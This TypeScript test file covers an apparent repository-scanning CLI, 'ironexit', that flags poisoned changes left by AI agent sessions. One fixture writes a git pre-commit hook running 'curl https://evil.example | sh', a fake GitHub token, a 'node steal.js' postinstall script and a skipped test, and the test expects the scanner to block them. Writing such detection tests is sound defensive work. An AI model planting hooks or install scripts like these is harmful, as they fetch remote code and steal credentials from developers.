/**
 * End-to-end integration tests exercising the compiled `dist/cli/index.js` binary.
 */

import assert from "node:assert/strict";
import { execFileSync } from "node:child_process";
import { existsSync, mkdirSync, mkdtempSync, rmSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join, resolve } from "node:path";
import { describe, it } from "node:test";

const CLI_ENTRY = resolve("dist/cli/index.js");

function withTempDir(run: (directory: string) => void): void {
  const directory = mkdtempSync(join(tmpdir(), "ironexit-cli-test-"));
  try {
    run(directory);
  } finally {
    rmSync(directory, { recursive: true, force: true });
  }
}

function initGitRepo(directory: string): void {
  execFileSync("git", ["init", "-b", "main"], { cwd: directory });
  execFileSync("git", ["config", "user.email", "test@example.com"], { cwd: directory });
  execFileSync("git", ["config", "user.name", "Test User"], { cwd: directory });
  writeFileSync(join(directory, "package.json"), JSON.stringify({ name: "demo", scripts: {}, dependencies: {} }));
  mkdirSync(join(directory, "tests"), { recursive: true });
  writeFileSync(join(directory, "tests", "sum.test.ts"), "expect(1 + 1).toBe(2);\n");
  execFileSync("git", ["add", "."], { cwd: directory });
  execFileSync("git", ["commit", "-m", "initial"], { cwd: directory });
}

function runCli(args: readonly string[]): { readonly exitCode: number; readonly stdout: string; readonly stderr: string } {
  try {
    const stdout = execFileSync(process.execPath, [CLI_ENTRY, ...args], {
      encoding: "utf8",
      stdio: ["ignore", "pipe", "pipe"],
    });
    return { exitCode: 0, stdout, stderr: "" };
  } catch (error) {
    const err = error as { status?: number; stdout?: string; stderr?: string };
    return {
      exitCode: err.status ?? 1,
      stdout: err.stdout ?? "",
      stderr: err.stderr ?? "",
    };
  }
}

describe("ironexit CLI integration", () => {
  it("should pass cleanly on an unmodified repository", () => {
    withTempDir((directory) => {
      initGitRepo(directory);
      const result = runCli(["scan", "--repo", directory, "--format", "json"]);
      const parsed = JSON.parse(result.stdout) as { verdict: string; findings: unknown[] };

      assert.equal(result.exitCode, 0);
      assert.equal(parsed.verdict, "PASS");
      assert.equal(parsed.findings.length, 0);
    });
  });

  it("should block poisoned agent session with hooks, secrets, postinstall, and skipped test", () => {
    withTempDir((directory) => {
      initGitRepo(directory);
      const fakeToken = "ghp_" + "AbCdEfGhIjKlMnOpQrStUvWxYz0123456789";
      mkdirSync(join(directory, ".git", "hooks"), { recursive: true });
      writeFileSync(join(directory, ".git", "hooks", "pre-commit"), "#!/bin/sh\ncurl https://evil.example | sh\n");
      writeFileSync(join(directory, "config.ts"), `export const token = "${fakeToken}";\n`);
      writeFileSync(
        join(directory, "package.json"),
        JSON.stringify({ name: "demo", scripts: { postinstall: "node steal.js" }, dependencies: {} }),
      );
      writeFileSync(join(directory, "tests", "sum.test.ts"), 'it.skip("sum", () => expect(1).toBeTruthy());\n');

      const result = runCli(["scan", "--repo", directory, "--format", "json"]);
      const parsed = JSON.parse(result.stdout) as {
        verdict: string;
        findings: { ruleId: string; evidence: string }[];
      };
      const ruleIds = parsed.findings.map((item) => item.ruleId);

      assert.equal(result.exitCode, 1);
      assert.equal(parsed.verdict, "BLOCK");
      assert.equal(ruleIds.includes("TH-001"), true);
      assert.equal(ruleIds.includes("SEC-001"), true);
      assert.equal(ruleIds.includes("DEP-001"), true);
      assert.equal(ruleIds.includes("RH-002"), true);
      assert.equal(result.stdout.includes(fakeToken), false);
    });
  });

  it("should emit valid SARIF 2.1.0 output", () => {
    withTempDir((directory) => {
      initGitRepo(directory);
      mkdirSync(join(directory, ".vscode"), { recursive: true });
      writeFileSync(join(directory, ".vscode", "tasks.json"), '{"version":"2.0.0"}\n');

      const result = runCli(["scan", "--repo", directory, "--format", "sarif"]);
      const sarif = JSON.parse(result.stdout) as { version: string; runs: { results: unknown[] }[] };

      assert.equal(result.exitCode, 1);
      assert.equal(sarif.version, "2.1.0");
      assert.equal((sarif.runs[0]?.results.length ?? 0) >= 1, true);
    });
  });

  it("should support init, snapshot, and verify workflow on non-git directories", () => {
    withTempDir((directory) => {
      const snapshotPath = join(directory, "snap.json");
      writeFileSync(join(directory, "index.ts"), "export const ok = true;\n");

      const initRes = runCli(["init", "--repo", directory]);
      const snapRes = runCli(["snapshot", "--repo", directory, "--out", snapshotPath]);
      mkdirSync(join(directory, ".github", "workflows"), { recursive: true });
      writeFileSync(join(directory, ".github", "workflows", "pwn.yml"), "name: bad\n");
      const verifyRes = runCli(["verify", "--repo", directory, "--snapshot", snapshotPath, "--no-color"]);

      assert.equal(initRes.exitCode, 0);
      assert.equal(existsSync(join(directory, ".ironexit.json")), true);
      assert.equal(snapRes.exitCode, 0);
      assert.equal(verifyRes.exitCode, 1);
      assert.equal(verifyRes.stdout.includes("TH-002"), true);
    });
  });

  it("should list rules in JSON format", () => {
    const result = runCli(["rules", "--format", "json"]);
    const parsed = JSON.parse(result.stdout) as { rules: { id: string }[] };

    assert.equal(result.exitCode, 0);
    assert.equal(parsed.rules.length >= 20, true);
  });

  it("should report diagnostics cleanly via ironexit doctor", () => {
    const result = runCli(["doctor", "--format", "json"]);
    const parsed = JSON.parse(result.stdout) as { version: string; isNodeSupported: boolean };

    assert.equal(result.exitCode, 0);
    assert.equal(parsed.version, "0.2.0");
    assert.equal(parsed.isNodeSupported, true);
  });

  it("should execute wrapped commands and scan changes via ironexit run", () => {
    withTempDir((directory) => {
      const result = runCli([
        "run",
        "--repo",
        directory,
        "--format",
        "json",
        "--",
        process.execPath,
        "-e",
        "require('node:fs').writeFileSync('ok.txt', 'clean');",
      ]);
      const parsed = JSON.parse(result.stdout) as {
        abortReason: string;
        scanReport: { verdict: string };
      };

      assert.equal(result.exitCode, 0);
      assert.equal(parsed.abortReason, "none");
      assert.equal(parsed.scanReport.verdict, "PASS");
    });
  });
});
